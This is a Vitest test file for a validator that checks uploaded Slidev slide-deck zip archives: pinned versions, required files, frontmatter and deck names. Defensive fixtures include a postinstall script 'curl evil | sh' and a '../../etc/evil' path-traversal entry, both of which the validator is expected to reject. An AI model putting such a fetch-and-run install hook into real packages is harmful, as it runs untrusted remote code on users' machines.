// @vitest-environment node
import { describe, it, expect } from "vitest";
import { zipSync, strToU8 } from "fflate";

import {
  extractAndValidateDeckZip,
  normalizeDeckName,
  isValidDeckName,
  PINNED_SLIDEV_CLI,
} from "./deckImport";

const validPackageJson = {
  name: "couche8-mon-deck",
  type: "module",
  private: true,
  scripts: {
    dev: "slidev slides.md --open",
    build: "slidev build slides.md",
    export: "slidev export slides.md --format pdf",
  },
  dependencies: {
    "@slidev/cli": PINNED_SLIDEV_CLI,
    "@slidev/theme-seriph": "0.25.0",
  },
};

const validSlides = `---
theme: seriph
title: Mon deck
layout: cover
---

<img src="/t-hex-2.svg" class="cover-logo" />

# Hello
`;

function deck(overrides: Record<string, string | null> = {}, prefix = "") {
  const base: Record<string, string | null> = {
    "slides.md": validSlides,
    "package.json": JSON.stringify(validPackageJson),
    "pnpm-lock.yaml": "lockfileVersion: '9.0'\n",
    "style.css": ":root {}",
    "public/t-hex-2.svg": "<svg/>",
    ...overrides,
  };
  const entries: Record<string, Uint8Array> = {};
  for (const [path, content] of Object.entries(base)) {
    if (content !== null) entries[prefix + path] = strToU8(content);
  }
  return zipSync(entries);
}

function pkg(patch: Record<string, unknown>) {
  return JSON.stringify({ ...validPackageJson, ...patch });
}

describe("extractAndValidateDeckZip", () => {
  it("accepts a deck following the Couche 8 template", () => {
    const result = extractAndValidateDeckZip(deck());
    expect(result.errors).toEqual([]);
    expect(result.ok).toBe(true);
    expect(result.packageName).toBe("couche8-mon-deck");
    expect([...result.files.keys()].sort()).toEqual([
      "package.json",
      "pnpm-lock.yaml",
      "public/t-hex-2.svg",
      "slides.md",
      "style.css",
    ]);
  });

  it("strips a single root folder and ignores __MACOSX / node_modules", () => {
    const zip = zipSync(
      Object.fromEntries(
        Object.entries({
          "mon-deck/slides.md": validSlides,
          "mon-deck/package.json": JSON.stringify(validPackageJson),
          "mon-deck/pnpm-lock.yaml": "x",
          "mon-deck/public/t-hex-2.svg": "<svg/>",
          "mon-deck/node_modules/foo/index.js": "evil",
          "__MACOSX/mon-deck/._slides.md": "junk",
        }).map(([k, v]) => [k, strToU8(v)]),
      ),
    );
    const result = extractAndValidateDeckZip(zip);
    expect(result.errors).toEqual([]);
    expect(result.files.has("slides.md")).toBe(true);
    expect(
      [...result.files.keys()].some((k) => k.includes("node_modules")),
    ).toBe(false);
  });

  it("reports every missing mandatory file", () => {
    const result = extractAndValidateDeckZip(
      deck({ "pnpm-lock.yaml": null, "package.json": null }),
    );
    expect(result.ok).toBe(false);
    expect(result.errors.join("\n")).toContain("pnpm-lock.yaml");
    expect(result.errors.join("\n")).toContain("package.json");
  });

  it("rejects `latest` and caret ranges", () => {
    const result = extractAndValidateDeckZip(
      deck({
        "package.json": pkg({
          dependencies: {
            "@slidev/cli": "latest",
            "@slidev/theme-seriph": "^0.25.0",
          },
        }),
      }),
    );
    expect(result.ok).toBe(false);
    expect(result.errors).toHaveLength(2);
    expect(result.errors[0]).toContain("latest");
  });

  it("rejects a @slidev/cli version other than the pinned one", () => {
    const result = extractAndValidateDeckZip(
      deck({
        "package.json": pkg({
          dependencies: {
            "@slidev/cli": "52.16.0",
            "@slidev/theme-seriph": "0.25.0",
          },
        }),
      }),
    );
    expect(result.ok).toBe(false);
    expect(result.errors[0]).toContain(PINNED_SLIDEV_CLI);
  });

  it("rejects lifecycle scripts and missing build script", () => {
    const result = extractAndValidateDeckZip(
      deck({
        "package.json": pkg({ scripts: { postinstall: "curl evil | sh" } }),
      }),
    );
    expect(result.ok).toBe(false);
    expect(result.errors.join("\n")).toContain('"build"');
    expect(result.errors.join("\n")).toContain("postinstall");
  });

  it("rejects a package name already used by another deck", () => {
    const result = extractAndValidateDeckZip(deck(), {
      existingPackageNames: new Set(["couche8-mon-deck"]),
    });
    expect(result.ok).toBe(false);
    expect(result.errors[0]).toContain("déjà utilisé");
  });

  it("requires theme and title in the slides.md frontmatter", () => {
    const noFm = extractAndValidateDeckZip(deck({ "slides.md": "# Hello" }));
    expect(noFm.errors[0]).toContain("frontmatter");

    const noTitle = extractAndValidateDeckZip(
      deck({ "slides.md": "---\ntheme: seriph\n---\n\n# Hi\n" }),
    );
    expect(noTitle.errors).toEqual([
      'slides.md : "title" manquant dans le frontmatter.',
    ]);
  });

  it("rejects path traversal entries", () => {
    const zip = zipSync({
      "slides.md": strToU8(validSlides),
      "../../etc/evil": strToU8("x"),
    });
    const result = extractAndValidateDeckZip(zip);
    expect(result.ok).toBe(false);
    expect(result.errors[0]).toContain("Chemins interdits");
  });

  it("errors on assets outside the deck and warns on missing public assets", () => {
    const result = extractAndValidateDeckZip(
      deck({
        "slides.md": `${validSlides}\n<img src="/missing.png" />\n<img src="../shared/logo.svg" />\n`,
      }),
    );
    expect(result.errors.join("\n")).toContain("../shared/logo.svg");
    expect(result.warnings.join("\n")).toContain("/missing.png");
  });

  it("rejects a non-zip payload", () => {
    const result = extractAndValidateDeckZip(strToU8("not a zip"));
    expect(result.ok).toBe(false);
  });
});

describe("deck names", () => {
  it("normalizes names", () => {
    expect(normalizeDeckName("Mon Deck Été.zip")).toBe("mon-deck-ete");
    expect(normalizeDeckName("../../etc")).toBe("etc");
  });

  it("validates names", () => {
    expect(isValidDeckName("mon-deck_2")).toBe(true);
    expect(isValidDeckName("")).toBe(false);
    expect(isValidDeckName(".hidden")).toBe(false);
    expect(isValidDeckName("a/b")).toBe(false);
  });
});
